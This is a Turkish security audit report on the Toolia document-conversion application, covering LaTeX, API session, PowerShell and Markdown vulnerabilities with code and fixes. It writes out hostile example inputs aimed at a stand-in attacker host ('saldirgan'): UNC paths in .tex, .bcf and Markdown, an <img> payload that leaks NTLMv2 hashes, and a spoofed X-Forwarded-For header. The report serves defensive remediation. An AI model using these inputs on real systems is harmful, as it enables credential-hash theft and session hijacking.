# Toolia — Kapsamlı Güvenlik Denetim Raporu

- **Tarih:** 2026-11-29
- **İncelenen sürüm:** `v0.15.0` (`HEAD` = `3ab4941`; özellikle `c734b0f..3ab4941` LaTeX → PDF commit'leri dahil projenin tamamı)
- **Denetim kapsamı:** LaTeX → PDF alt sistemi, API/oturum/yetkilendirme ve telefon modu (LAN), belge dönüştürücüleri (HTML, Markdown, Office, PDF, OCR, resim) ve alt süreçler, ön yüz (React/Vite), masaüstü tümleşmesi (`native.py`, `desktop.py`, `kurulum.py`), güncelleme, paketleme (`paket/derle.py`) ve CI/CD.
- **Yöntem:** Salt-okunur kaynak kod incelemesi ve kritik/yüksek bulguların yerel ortamda doğrudan kod/ayrıştırıcı doğrulaması.

---

## Özet Tablo

| Kimlik | Önem | Alan | Başlık | Dosya(lar) |
|---|---|---|---|---|
| **G-01** | Kritik | Masaüstü / Kurulum / API | PowerShell Unicode tek tırnak (`U+2018`–`U+201B`) ile keyfi komut çalıştırma (RCE) | `src/toolia/native.py`, `src/toolia/api/routes_settings.py`, `src/toolia/kurulum.py`, `paket/derle.py` |
| **G-02** | Kritik | Sunucu / Oturum | Uvicorn `ProxyHeadersMiddleware` + `loopback_peer_is_same_user()` fail-open ile deterministik oturum çalma | `src/toolia/desktop.py`, `src/toolia/native.py`, `src/toolia/api/app.py` |
| **L-01** | Kritik | LaTeX (v0.15.0) | K3 (`unsafe_bib_sources`) XML ayrıştırıcı farkıyla tam atlatma (`biber` UNC/ağ/yerel dosya sızıntısı) | `src/toolia/convert/latex.py` |
| **L-02** | Kritik / Yüksek | LaTeX (v0.15.0) | Derleme başlamadan önce Python sürecinden UNC/SMB + NTLMv2 sızıntısı (`find_main`, `_engine_sources`) | `src/toolia/convert/latex.py` |
| **G-03** | Yüksek | API / SPA | Kimlik doğrulamasız `GET /{path:path}` üzerinden çapraz-site & LAN UNC/SMB NTLMv2 sızıntısı | `src/toolia/api/app.py` |
| **G-04** | Yüksek | Markdown / HTML | `AssetResolver.resolve()` ve `browser.file_url_path()`/`render.py` içinde kontrol öncesi UNC/SMB NTLMv2 sızıntısı | `src/toolia/convert/markdown/parser.py`, `src/toolia/convert/browser.py`, `src/toolia/convert/markdown/render.py` |
| **G-05** | Yüksek | Başsız Tarayıcı | `page.route()` yerine `context.route()` eksikliği (`window.open` popup atlatması) ve DNS engeli eksikliği | `src/toolia/convert/browser.py`, `src/toolia/convert/html.py` |
| **G-06** | Yüksek | Ön Yüz / Markdown | Temizlenmemiş ham HTML + `sandbox="allow-scripts allow-same-origin"` (`meta refresh`, `/api/update`) ve CSP'siz `--html` | `web/src/components/PreviewFrame.tsx`, `src/toolia/convert/markdown/parser.py`, `document.py`, `render.py` |
| **G-07** | Yüksek | OCR / Alt Süreç | OCR alt sürecinde CWD Python modül kaçırma (RCE) (`-P` ve `cwd=tmp` eksik) | `src/toolia/core/ocr.py` |
| **G-08** | Yüksek | PDF Sıkıştırma | Ghostscript `@dosya` / `-bayrak` enjeksiyonu ve `-sOutputFile` `%` riski | `src/toolia/core/compress.py`, `src/toolia/cli.py` |
| **G-09** | Yüksek | Motorlar / Windows | `find_on_path()` `PATHEXT` `.bat`/`.cmd` (BatBadBut) yüzeyi ve tam yolsuz sistem ikilileri (CWD kaçırma) | `src/toolia/engines.py`, `src/toolia/native.py`, `src/toolia/kurulum.py`, `src/toolia/desktop.py`, `paket/derle.py` |
| **G-10** | Yüksek | Ayarlar / Masaüstü | `POST /api/pick-folder` ve `PUT /api/settings` (`vault_path`) içinde UNC/SMB NTLMv2 sızıntısı | `src/toolia/native.py`, `src/toolia/api/routes_settings.py` |
| **G-11** | Yüksek | LAN / Yetkilendirme | Şablonlar (`/api/md/snippets`) için LAN sahip yalıtımı yok (okuma/silme/değiştirme + host yol ifşası) | `src/toolia/api/routes_snippets.py`, `src/toolia/snippets.py` |
| **G-12** | Yüksek | Office | LibreOffice profilinde ve ortamında ölü proxy (ağ yalıtımı) ve `WriterWeb` bağlantı sertleştirmesi eksik | `src/toolia/convert/office.py` |
| **G-13** | Yüksek | Paketleme | Gömülü Python 3.11.9, doğrulanmamış ZIP SHA-256 + `extractall` ve `uv export --no-hashes` | `paket/derle.py` |
| **L-03** | Yüksek | LaTeX (v0.15.0) | Windows'ta TeX/LuaLaTeX + denetlenmeyen `bibtex` `.aux` üzerinden UNC/DNS/SMB veri sızdırma | `src/toolia/convert/latex.py`, `tests/guvenlik/ag_cikisi.py` |
| **L-04** | Yüksek | LaTeX (v0.15.0) | `lualatex` `--nosocket` olmadan otomatik seçiliyor; TeX/LuaTeX alt sürüm denetimi yok (CVE-2023-32700 / < 1.18) | `src/toolia/convert/latex.py`, `src/toolia/engines.py` |
| **L-05** | Yüksek | LaTeX (v0.15.0) | Temizlenmeyen `_Runner.env`: TeX Live `openin_any=p`/`openout_any=p`/`shell_escape=f` yok, yapılandırma/sır devralımı | `src/toolia/convert/latex.py` |
| **L-06** | Orta-Yüksek | LaTeX (v0.15.0) | Eksik K2 bayrakları (`biber` `--output-directory=.`, `--logfile`) ve ana dosya adı kenar durumları (`...tex`, baştaki boşluk) | `src/toolia/convert/latex.py` |
| **M-01** | Orta-Yüksek | API / DoS | Disk dolumu ve bellek OOM vektörleri (`GET /api/zip`, `POST /api/signatures`, `thumb`, `ImageOp`, chunked/LAN pin) | `routes_files.py`, `routes_content.py`, `limits.py`, `core/content.py` |
| **M-02** | Orta | Çekirdek / DoS | Sayfa aralığı çoğaltma, çok kareli TIFF / `extract_images` pixmap bombası, Office zip/XML ve OCR/LaTeX bellek/disk DoS | `ranges.py`, `images.py`, `office.py`, `ocr.py`, `latex.py`, `proc.py`, `manager.py`, `models.py` |
| **M-03** | Orta | API / LAN | Middleware sırası (kimliksiz 507 disk ifşası), `PreviewAssets` sahip/kilit/anahtar paylaşımı, `SessionGuard` / SSE / LAN bilgi ifşası | `app.py`, `limits.py`, `routes_md.py`, `security.py`, `routes_jobs.py`, `routes_settings.py` |
| **M-04** | Orta | LaTeX (v0.15.0) | CLI yerinde derlemede üst klasöre yazma/tarama, XeLaTeX `xdvipdfmx`/`mgs.exe`, `CON.foo.tex` / `NUL .tex` kenar durumları | `cli.py`, `latex.py`, `core/pdfio.py`, `workers.py` |
| **M-05** | Orta | PDF / Office | `clean_metadata()` eksik aktif içerik temizliği (`/Launch`, `/URI`, `/AA`, `/FileAttachment`, `/Thumb`) ve CSV formül enjeksiyonu | `src/toolia/core/security.py`, `src/toolia/convert/office.py` |
| **M-06** | Orta | Kurulum / CI | Kaldırma `.cmd`'sinde `%VAR%`/sabit `%TEMP%`, `baslat.bat` `%*` masaüstü kısayolu, SHA sabitlenmemiş GitHub Actions | `src/toolia/kurulum.py`, `baslat.bat`, `kurulum/kisayollar.ps1`, `.github/workflows/ci.yml` |
| **D-01** | Düşük / Bilgi | Çeşitli | `update.py` `html_url` doğrulaması, Linux `.desktop` `%`/satır sonu, `localStorage` taslaklar, KaTeX `maxSize`, host yol ifşaları | `update.py`, `kurulum.py`, `latex.py`, `html.py`, `document.py`, `drafts.ts`, `desktop.py`, `settings.py` |

---

## Bölüm 1 — Son Commitler / v0.15.0 (LaTeX → PDF) Bulguları

> `3ab4941` sürüm yükseltme birleştirmesidir; yeni saldırı yüzeyi `03706af` ve denetim yaması `71a79f9` ile eklenen `src/toolia/convert/latex.py` ve ilişkili entegrasyonlardır. `LATEX_DENETIM_RAPORU.md` içindeki K1 (`makeglossaries-lite` kaldırılması) sağlam biçimde kapanmış; ancak K2, K3 ve yeni ön-tarama kodlarında kritik/yüksek açıklar kalmıştır.

### L-01 [KRİTİK] — K3 (`unsafe_bib_sources`) XML Ayrıştırıcı Farkıyla Tam Atlatma

- **Konum:** `src/toolia/convert/latex.py:916-932`, `960-985`
- **Mevcut kod:**
  ```python
  _DATASOURCE = re.compile(r"<bcf:datasource\b([^>]*)>([^<]*)</bcf:datasource>")
  _URL_SCHEME = re.compile(r"^[A-Za-z][A-Za-z0-9+.-]*:")

  def unsafe_bib_sources(bcf: Path) -> list[str]:
      text = bcf.read_text(encoding="utf-8", errors="replace") if bcf.is_file() else ""
      if "<!DOCTYPE" in text or "<!ENTITY" in text:
          return ["(.bcf içinde DOCTYPE/ENTITY)"]
      bad = []
      for _attrs, raw in _DATASOURCE.findall(text):
          src = html.unescape(raw).strip()
          norm = src.replace("\\", "/")
          if (_URL_SCHEME.match(norm) or norm.startswith("/") or ".." in norm.split("/")
                  or not src):
              bad.append(src or "(boş)")
      return bad
  ```
- **Kök neden:** `-no-shell-escape` açıkken bile herhangi bir `.tex` dosyası `\immediate\openout\f=\jobname.bcf` ile çalışma klasörüne keyfi XML yazabilir. `biber` `.bcf` dosyasını gerçek bir XML ayrıştırıcısıyla (`XML::LibXML` / `libxml2`) okurken, Toolia tek bir regex ile tarıyor ve regex eşleşmediğinde **fail-open (`return []`)** davranıp `biber`'ı çalıştırıyor. Şu 6 geçerli XML biçiminin tümü regex'i sıfır eşleşmeyle atlatır:
  1. **CDATA bölümü:** `<bcf:datasource ...><![CDATA[\\saldirgan\paylasim\a.bib]]></bcf:datasource>` (`[^<]*` eşleşmez).
  2. **XML yorumu:** `<bcf:datasource ...>\\<!--x-->saldirgan\paylasim\a.bib</bcf:datasource>`.
  3. **Kapanış etiketinde boşluk:** `</bcf:datasource >`.
  4. **Öznitelik içinde `>`:** `<bcf:datasource x=">" ...>...</bcf:datasource>` (`([^>]*)` erken durur).
  5. **UTF-16 / UTF-32 kodlamalı XML:** `read_text(encoding="utf-8", errors="replace")` NUL baytlı metin okuduğu için hem `<!DOCTYPE`/`<!ENTITY` kontrolü hem `_DATASOURCE` eşleşmesi başarısız olur; `libxml2` ise BOM/kodlamadan otomatik ayrıştırır.
  6. **Alternatif/varsayılan XML ad alanı** (`<datasource xmlns="https://sourceforge.net/projects/biblatex">`) veya **`glob="true"` + `~/`** (`File::Glob` tildayı `$HOME` olarak genişletir).
- **Etki:** `_biber_env()` içindeki ölü `HTTP_PROXY=http://127.0.0.1:9` yalnızca HTTP istemcisini keser; **Windows UNC yolları (`\\<kodlanmis-sir>.saldirgan\p\a.bib`) proxy'yi tamamen atlar**. TeX/LuaLaTeX'in 1. geçişte diskten veya `os.getenv`'den okuduğu veriler `.bcf` içine yazılarak DNS + SMB/NTLMv2 üzerinden dışarı sızdırılabilir; ayrıca proje dışı yerel dosyalar (`C:/...`, `/etc/...`, `../../...`) `biber`'a okutulabilir.
- **Nasıl kapatılır:**
  1. `.bcf` dosyasını ham bayt olarak okuyun (boyut sınırı koyun, ör. 8 MB); UTF-16/UTF-32 BOM'larını ve geçersiz UTF-8'i reddedin; `<!DOCTYPE`, `<!ENTITY` veya işleme yönergelerini reddedin.
  2. Regex yerine gerçek XML ayrıştırıcı (`xml.etree.ElementTree.fromstring` veya `defusedxml`) kullanın; herhangi bir `ParseError` durumunda **fail-closed** davranıp `biber`'ı reddedin.
  3. Ad alanı ön ekinden bağımsız yerel adı `datasource` olan tüm öğeleri kontrol edin: `location="remote"` veya `glob="true"` ise reddedin; metin boş, `~` ile başlıyor, URL şeması, `/`, `\`, `:` ya da `..` içeriyorsa veya `(main.parent / src).resolve()` proje dışındaysa/sembolik bağsa `biber`'ı çalıştırmayın.
  4. `<bcf:option>` öğelerinde `output_directory`, `output_file`, `logfile` gibi yol değiştiren anahtarları da reddedin.

---

### L-02 [KRİTİK / YÜKSEK] — Derleme Başlamadan Python Sürecinden UNC/SMB + NTLMv2 Sızıntısı

- **Konum:** `src/toolia/convert/latex.py:211-219`, `240-243`, `277-289`
- **Mevcut kod:**
  ```python
  def _ref_targets(ref: str, dirs: list[Path]) -> set[str]:
      ref = ref.strip()
      out = set()
      for d in dirs:
          q = d / ref
          out.add(_key(q))                        # _key() path.resolve() çağırır!
          out.add(_key(Path(str(q) + ".tex")))
      return out
  ...
  for ref in _INCLUDES.findall(code)[:50]:
      for target in (main.parent / ref.strip(), main.parent / (ref.strip() + ".tex")):
          if target.is_file() and target.resolve().is_relative_to(main.parent.resolve()):
              parts.append(_code(_read(target)))
              break
  ...
  for n in names:
      for ext in (".sty", ".cls"):
          local = main.parent / (n + ext)
          if local.is_file():                     # is_relative_to kontrolü hiç yok!
              parts.append(_code(_read(local)))
  ```
- **Kök neden:** Windows'ta `Path("C:/tmp/proje") / "//saldirgan/p/x"` temel klasörü düşürüp `WindowsPath('//saldirgan/p/x')` üretir. Üç ayrı noktada güvenlik denetiminden önce (ya da hiç denetim olmadan) Win32 dosya sistemi çağrısı yapılır:
  1. `find_main()` → `_ref_targets()` → `_key()` (`latex.py:217-218`): `\input{//saldirgan/p/x}` için doğrudan `path.resolve()` çalışır (motor elle `pdflatex` seçilse bile).
  2. `_engine_sources()` (`latex.py:279`): Sol taraftaki `target.is_file()` sağdaki `is_relative_to(...)` kontrolünden **önce** SMB'ye çıkar.
  3. `_engine_sources()` (`latex.py:287-289`): `\usepackage{//saldirgan/p/x}` ve `\documentclass{...}` için hiç `is_relative_to` denetimi yoktur; hem SMB isteği çıkarır hem proje dışındaki yerel `.sty`/`.cls` dosyalarını okur.
- **Etki:** Tek bir `.tex` dosyasıyla daha TeX motoru başlamadan Python Toolia süreci üzerinden DNS + SMB (TCP 445) / WebDAV bağlantısı tetiklenir ve Windows NTLMv2 özeti sızar.
- **Nasıl kapatılır:** Herhangi bir `is_file()`/`resolve()` çağrısından önce çalışan saf sözdizimsel bir `_safe_local_ref(base: Path, raw: str) -> Path | None` yardımcısı yazın: boş dize, baştaki `/` veya `\`, `:`, `..`, kontrol karakterleri ve Windows ayrılmış adlarını reddedin; `PurePosixPath` parçalarıyla `base`'e ekleyin; ancak ondan sonra `resolved.is_relative_to(base_resolved)` ve `not candidate.is_symlink()` kontrolü yapın.

---

### L-03 [YÜKSEK] — Windows'ta TeX Motorları ve Denetlenmeyen `bibtex` Üzerinden UNC/DNS/SMB Veri Sızdırma

- **Konum:** `src/toolia/convert/latex.py:556-563`, `998-1008`; `tests/guvenlik/ag_cikisi.py:222-268`; `GUVENLIK_PLANI.md:287-288`
- **Kök neden:**
  1. `GUVENLIK_PLANI.md:287-288` TeX/LuaLaTeX'in disk okuma yüzeyini *"sonuç yalnız yerel PDF'e gider"* varsayımıyla kabul etmektedir. Ancak Windows'ta MiKTeX (`openin_any=p` yok) ve varsayılan TeX Live (`openin_any=a`) üzerinde `\openin`, `\input`, `\includegraphics` ve LuaLaTeX `io.open`/`lfs.attributes` doğrudan UNC yolu (`//<sızdırılan-veri>.saldirgan/p/x`) açabilir. Bu işlem HTTP vekilini atlar; DNS sorgusu (445 kapalı olsa bile alt alan adıyla veri kaçırma) ve SMB/WebDAV + NTLMv2 bağlantısı başlatır.
  2. `bibtex` çağrısında (`latex.py:998-1003`) yalnızca `_BIBDATA.search(text)` bakılır; `.aux` içindeki `\bibdata{...}`, `\bibstyle{...}` ve `\@input{...}` yolları hiç denetlenmez (`\bibdata{//saldirgan/p/x}` veya `../../...` doğrudan geçer).
- **Nasıl kapatılır:**
  1. `bibtex` öncesinde `.aux` içindeki `\bibdata{...}`, `\bibstyle{...}`, `\@input{...}` yollarını ayrıştırıp mutlak, UNC, sürücü harfli veya `..` içeren yolları reddedin.
  2. TeX Live'da ortam değişkeniyle `openin_any=p` zorunlu kılın (`L-05`).
  3. Windows MiKTeX için ya derlemeyi ağ erişimi kapalı Windows AppContainer/kısıtlı iş ortamında çalıştırın ya da `GUVENLIK_PLANI.md` ve `KULLANIM.md` içinde güvenilmeyen `.tex` belgelerinin Windows'ta UNC/DNS/SMB isteği çıkarabileceği uyarısını açıkça belgeleyin; `tests/guvenlik/ag_cikisi.py` testine UNC sondası ekleyin.

---

### L-04 [YÜKSEK] — `lualatex`'in `--nosocket` Olmadan Otomatik Seçilmesi ve TeX/LuaTeX Alt Sürüm Denetimi Eksikliği

- **Konum:** `src/toolia/convert/latex.py:293-307`, `556-563`; `src/toolia/engines.py:30-31`, `430-462`
- **Kök neden ve etki:** `engine="auto"` varsayılanında güvenilmeyen bir `.tex` belgesi `% !TEX program = lualatex` veya `\directlua` ile sessizce `lualatex` seçtirebilir. Ancak `lualatex` çağrısında `--nosocket` verilmiyor ve `detect_latex()` (Ghostscript ve LibreOffice'in aksine) hiçbir alt sürüm kontrolü yapmıyor:
  - **LuaTeX < 1.17.0** (TeX Live ≤ 2022, güncel olmayan Ubuntu 22.04, MiKTeX < 23.5): **CVE-2023-32700 (CVSS 9.8 — RCE)** `debug.getupvalue` üzerinden `-no-shell-escape`'i atlatır; **CVE-2023-32668** sınırsız `luasocket` ağ erişimi açar.
  - **LuaTeX < 1.18.0** (TeX Live 2023, Debian 12, Ubuntu 24.04 varsayılan): `os.remove`, `os.rename`, `lfs.chdir`, `lfs.mkdir`, `lfs.rmdir`, `lfs.link` üzerinde `openout_any=p` denetimi yoktur; `lfs.chdir("<hedef>")` + yazma ile proje klasörü dışına dosya yazılabilir veya kullanıcı dosyaları silinebilir.
- **Nasıl kapatılır:**
  1. `lualatex` çağrısına her zaman `--nosocket` bayrağı ekleyin.
  2. `engines.detect_latex()` içinde `lualatex --version` / TeX Live / MiKTeX sürüm denetimi yapın: `LuaTeX < 1.17.0` tespit edilirse `lualatex` kullanımını engelleyin (CVE-2023-32700), `< 1.18.0` ise güvenlik uyarısı gösterin.
  3. `--safer` seçeneğinin `fontspec`/`luaotfload` ile uyumluluğunu değerlendirin; uyumlu değilse en azından `\directlua` nedeniyle sessizce `lualatex`'e yükseltme yaparken uyarı/onay ekleyin.

---

### L-05 [YÜKSEK] — Temizlenmeyen Süreç Ortamı (`_Runner.env`) ve TeX Live Kısıtlarının Eksikliği

- **Konum:** `src/toolia/convert/latex.py:527-531`, `715-718`, `935-943`
- **Kök neden ve etki:** `_Runner.__init__`, `dict(os.environ)` kopyalamaktadır:
  1. TeX Live için `openin_any=p`, `openout_any=p`, `shell_escape=f` ortam değişkenleri hiç ayarlanmıyor (TeX Live varsayılanı `openin_any=a` olduğundan Linux'ta `/etc/passwd`, `~/.ssh/id_rsa`, Toolia `config.toml` okunabilir).
  2. Host ortamında `TEXMFCNF`, `DVIPDFMXINPUTS`, `TEXINPUTS`, `BIBINPUTS`, `BSTINPUTS`, `LUAINPUTS`, `TEXMFOUTPUT`, `MIKTEX_ALLOWUNSAFEOUTPUTFILES`, `BIBER_CONF`, `PERL5OPT`, `PERL5LIB` varsa devralınıyor (ör. `TEXMFCNF` veya `DVIPDFMXINPUTS` içinde `.` varsa projeye konulan `texmf.cnf`/`dvipdfmx.cfg` ile doğrudan RCE).
  3. Kullanıcının tüm gizli ortam değişkenleri (`AWS_*`, `GITHUB_TOKEN`, API/veritabanı anahtarları) `lualatex` (`os.getenv`), `biber` ve Ghostscript'e (`_convert_eps`) aktarılıyor; L-01 veya L-03 ile birleşince dışarı sızdırılabilir.
- **Nasıl kapatılır:** `_Runner.env` ve `_convert_eps` ortamını dar bir OS beyaz listesinden (`PATH`, `SYSTEMROOT`, `COMSPEC`, `WINDIR`, `TEMP`, `TMP`, `LOCALAPPDATA`, `APPDATA`, `USERPROFILE`, `HOME`, `LANG`, `LC_*`, `XDG_*`, `FONTCONFIG_*`) kurun; yukarıdaki TeX/Perl/Biber değişkenlerini temizleyip `openin_any=p`, `openout_any=p`, `shell_escape=f`, `MIKTEX_ALLOWUNSAFEOUTPUTFILES=false` değerlerini açıkça atayın; proje klasöründeki `texmf.cnf`, `dvipdfmx.cfg`, `xdvipdfmx.cfg`, `miktex.ini` dosyaları için uyarı üretin.

---

### L-06 [ORTA-YÜKSEK] — Eksik K2 Bayrakları ve Ana Dosya Adı Doğrulama Boşlukları

- **Konum:** `src/toolia/convert/latex.py:87-93`, `515`, `563`, `750-752`, `974-979`, `1002`, `1031`
- **Kök neden:**
  1. `biber` çağrısında `--output-directory=.` ve `--logfile={stem}.blg` eksik; yalnızca göreli `--output-file={stem}.bbl` verilmiş.
  2. `...tex` dosya adı `_check_part`'tan geçip `main.stem == ".."` üretir; `biber`, `bibtex` ve `makeindex`'e `..` olarak geçer.
  3. `_check_part` yalnız sondaki nokta/boşluğu (`rstrip(". ")`) denetler; `" &fmt.tex"` gibi **baştaki boşluklu** adlar `main.name.startswith(_UNSAFE_MAIN_START)` denetimini atlatır (TeX komut satırı tamponunda baştaki boşlukları atlayıp `&`/`*`/`\` işler).
- **Nasıl kapatılır:** `biber`'a `["--noconf", "--output-directory=.", f"--output-file={stem}.bbl", f"--logfile={stem}.blg", "--", stem]` geçin; `_check_part` içinde `part != part.strip()` kontrolü ekleyin; `compile_project` içinde `main.name.lstrip().startswith(_UNSAFE_MAIN_START)` ve `main.stem in ("", ".", "..")` / `main.name.startswith(".")` denetimini zorunlu kılın.

---

## Bölüm 2 — Proje Geneli Kritik ve Yüksek Bulgular

### G-01 [KRİTİK] — PowerShell Unicode Tek Tırnak Enjeksiyonu ile Keyfi Komut Çalıştırma (RCE)

- **Konum:**
  - `src/toolia/native.py:36`, `63-64`, `100-112` (erişim: `src/toolia/api/routes_settings.py:141-148`, `POST /api/pick-folder`)
  - `src/toolia/kurulum.py:84-93`, `156-174` (`_ps_str` / `create_shortcuts`)
  - `paket/derle.py:206-210` (`check_signature`, hiç kaçış yok)
- **Mevcut kod:**
  ```python
  # src/toolia/native.py:63-64, 104-110
  def _ps_literal(text: str) -> str:
      return text.replace("'", "''")

  script = (_PICK_SCRIPT.replace("__ACIKLAMA__", _ps_literal(description))
            .replace("__BASLANGIC__", _ps_literal(initial or "")))
  encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
  out = subprocess.run(
      ["powershell.exe", "-NoProfile", "-NonInteractive", "-STA", "-ExecutionPolicy",
       "Bypass", "-EncodedCommand", encoded], ...)
  ```
- **Kök neden:** Windows PowerShell 5.1 ayrıştırıcısı (`System.Management.Automation.Language.Parser`), Unicode tek tırnak karakterlerini — **`U+2018` (`‘`), `U+2019` (`’`), `U+201A` (`‚`), `U+201B` (`‛`)** — ASCII `'` (`U+0027`) ile eşdeğer dize kapatıcı olarak kabul eder (yerel Windows PowerShell 5.1 üzerinde canlı doğrulandı). `_ps_literal()` ve `_ps_str()` yalnızca ASCII `'` kaçırdığı için `U+2019` içeren `initial` değeri `$start = '...'` ifadesinden çıkıp `-ExecutionPolicy Bypass` altında keyfi PowerShell kodu yürütür. `kurulum.py`'de tipografik kesme işareti içeren kurulum/kullanıcı yolları da aynı biçimde etkilenir.
- **Etki:** Sunucu kullanıcısı haklarıyla doğrudan **RCE**. `G-02` ile zincirlendiğinde paylaşılan Windows makinesindeki başka bir kullanıcı kurban adına keyfi kod çalıştırabilir; olası bir yerel XSS/CSRF anında tam makine ele geçirmesine yükselir.
- **Nasıl kapatılır:**
  1. Dinamik hiçbir veriyi PowerShell kaynak koduna gömmeyin. Sabit bir betik kullanıp değerleri yalnızca **ortam değişkenleriyle** (`env["TOOLIA_PICK_START"]`, betikte `$env:TOOLIA_PICK_START`) veya `stdin` üzerinden geçin.
  2. Aynı değişikliği `kurulum.py:create_shortcuts` ve `paket/derle.py:check_signature` (`$env:TOOLIA_EXE`) için de uygulayın.
  3. Linux `native.py:83` `kdialog` çağrısında `-` ile başlayan klasör adları için `start = str(Path(initial).resolve())` / `--` kullanın.

---

### G-02 [KRİTİK] — Uvicorn `ProxyHeadersMiddleware` + `loopback_peer_is_same_user()` Fail-Open ile Deterministik Oturum Çalma

- **Konum:** `src/toolia/desktop.py:299-301`, `src/toolia/native.py:183-207`, `src/toolia/api/app.py:205-216`, `298-304`, `340-346`
- **Mevcut kod:**
  ```python
  # src/toolia/desktop.py:299-301 (varsayılan: proxy_headers=True, forwarded_allow_ips="127.0.0.1")
  self.server = uvicorn.Server(uvicorn.Config(self.app, host=host, port=settings.port,
                                              log_level="warning", log_config=None,
                                              timeout_graceful_shutdown=5))

  # src/toolia/native.py:200-202
  owners = {c.pid for c in conns if c.laddr and c.laddr.ip == ip and c.laddr.port == port}
  if not owners:
      return True
  ```
- **Kök neden:**
  1. `uvicorn.Config` varsayılan olarak `ProxyHeadersMiddleware`'i `forwarded_allow_ips="127.0.0.1"` ile etkinleştirir. Loopback'ten bağlanan herhangi bir istemci `X-Forwarded-For: 127.0.0.1` gönderdiğinde Uvicorn `scope["client"]` değerini `("127.0.0.1", 0)` olarak yeniden yazar (`port = 0`).
  2. `loopback_peer_is_same_user()` TCP tablosunda `port == 0` eşleşmesi bulamaz ve testler geçsin diye bırakılmış `if not owners: return True` satırıyla **fail-open** olarak izin verir.
  3. LAN kapalıyken `X-Forwarded-For: 1.2.3.4` gönderildiğinde `_same_windows_user` `1.2.3.4 not in LOOPBACK_HOSTS` deyip kontrolü atlar; `app.py:214` (`if not settings.lan or _is_local(request)`) yine `sessions.local` çerezini verir.
  4. `FORWARDED_ALLOW_IPS=*` ortamda tanımlıysa LAN'daki kimliksiz bir cihaz `X-Forwarded-For: 127.0.0.1` ile yerel oturumu uzaktan çalabilir.
  5. Linux/macOS'ta (`native.py:192`) işlev koşulsuz `True` döner (aynı-UID kontrolü yok).
- **Etki:** Paylaşılan/RDP Windows makinelerinde başka bir kullanıcı %100 deterministik biçimde kurbanın `sessions.local` çerezini çalıp tüm dosyalarına, Obsidian kasasına, LaTeX'e ve `G-01` üzerinden kurban hesabında RCE'ye erişir (`GUVENLIK_PLANI.md` Adım 8 koruması tamamen düşer).
- **Nasıl kapatılır:**
  1. `desktop.py:299` içinde `uvicorn.Config(..., proxy_headers=False, server_header=False)` geçin.
  2. `native.loopback_peer_is_same_user()` içinde **`if port <= 0 or not owners: return False`** (fail-closed) yapın; ASGI `TestClient` testleri için üretim davranışını gevşetmek yerine test fikstüründe monkeypatch/açık bayrak kullanın; IPv4-mapped IPv6 (`::ffff:127.0.0.1`) ve `raddr` eşleştirmesi yapın.
  3. Linux'ta `psutil.Process(pid).uids()` üzerinden aynı-UID denetimi ekleyin.
  4. `app.py:214` ve `344`'te `sessions.local` çerezini yalnızca `_is_local(request)` doğruysa verin.

---

### G-03 [YÜKSEK] — Kimlik Doğrulamasız SPA Yakalayıcısından (`GET /{path:path}`) Çapraz-Site & LAN UNC/SMB NTLMv2 Sızıntısı

- **Konum:** `src/toolia/api/app.py:323-329`
- **Mevcut kod:**
  ```python
  @app.get("/{path:path}", include_in_schema=False)
  def spa(path: str, request: Request, t: str = ""):
      if path.startswith("api/"):
          return JSONResponse({"detail": "Bulunamadı"}, status_code=404)
      candidate = (dist / path).resolve()
      if path and candidate.is_file() and candidate.is_relative_to(dist.resolve()):
          return FileResponse(candidate)
  ```
- **Kök neden:** `spa()` `/api/` dışında olduğu için `SessionGuard` çalışmaz ve 327–329. satırlar hem LAN `_trusted()` hem de `candidate.is_relative_to(...)` kontrolünden **önce** dosya sistemine erişir. Windows'ta `/%5c%5csaldirgan%5cpaylasim%5ca` veya `///saldirgan/paylasim/a` isteği `dist / path` ifadesini UNC `WindowsPath` yapar; `.resolve()` ve `.is_file()` anında dışarı TCP 445 SMB bağlantısı açar (`%00` ayrıca yakalanmayan `ValueError` / HTTP 500 üretir).
- **Etki:** **Varsayılan yerel kipte (LAN kapalıyken bile)** kullanıcının tarayıcısında açtığı zararlı herhangi bir web sitesi (`<img src="http://127.0.0.1:8790/%5c%5csaldirgan%5cs%5ca">`) kimlik doğrulaması olmadan Windows kullanıcısının **NTLMv2 parolasının özetini** dışarı sızdırabilir (`CORP: same-origin` yalnızca yanıtın okunmasını keser, sunucudaki SMB çıkışını durdurmaz). LAN modunda kimliksiz herhangi bir ağ cihazı da aynı sızıntıyı veya SMB zaman aşımıyla iş parçacığı kilitlemesini tetikleyebilir.
- **Nasıl kapatılır:** Başlangıçta `dist` altındaki izinli statik dosyaları bellek içi `dict[str, Path]` sözlüğüne toplayın ve yalnızca sözlükten arayın (güvenilmeyen `path` ile hiç dosya sistemi çağrısı yapılmasın). Ek savunma olarak `\`, `:`, `\x00`, baştaki `/` ve `..` içeren yolları en başta reddedin.

---

### G-04 [YÜKSEK] — Markdown `AssetResolver` ve `browser.file_url_path()`/`render.py` İçinde UNC/SMB + NTLMv2 Sızıntıları

- **Konum:** `src/toolia/convert/markdown/parser.py:122-137`, `src/toolia/convert/browser.py:141-158, 179-186`, `src/toolia/convert/markdown/render.py:201-210`
- **Kök neden:**
  1. `AssetResolver.resolve()` (`parser.py:128-133`): `self.base_dir / name` işleminde `![](//saldirgan/p/a.png)` veya `![[\\saldirgan\p\a.png]]` (veya `unquote` ile çözülen `%5C%5C...`) UNC yoluna döner; **`c.is_file()`** çağrısı `self._allowed(c.resolve())` kontrolünden **önce** SMB/NTLMv2 isteğini başlatır (`POST /api/md/preview` ve `md_to_pdf` üzerinden eşleşmiş telefon dahil erişilebilir). Ayrıca `confine=False` (CLI / Gönder menüsü) modunda `_allowed()` her zaman `True` döner.
  2. `browser.file_url_path()` (`browser.py:153-156`): `file:////192.0.2.1/p/a` (`netloc=""`) ve `file://localhost//192.0.2.1/p/a` (`netloc="localhost"`) `LOCAL_FILE_HOSTS`'tan geçip `url2pathname` ile `\\192.0.2.1\p\a` UNC yoluna döner. Hem `browser.py:183` hem `render.py:208` (`window.__sonuc.broken` içindeki ham HTML `<img src="file:////saldirgan/p/a">` dahil) hemen **`path.resolve()`** çağırarak Python sürecinden doğrudan SMB/NTLMv2 bağlantısı açar.
- **Nasıl kapatılır:**
  1. `AssetResolver.resolve()` başında her zaman UNC yollarını (`//`, `\\`, `PureWindowsPath(name).drive.startswith("\\\\")`), `confine=True` iken de tüm mutlak/sürücülü/`..` yollarını dosya sistemine dokunmadan reddedin.
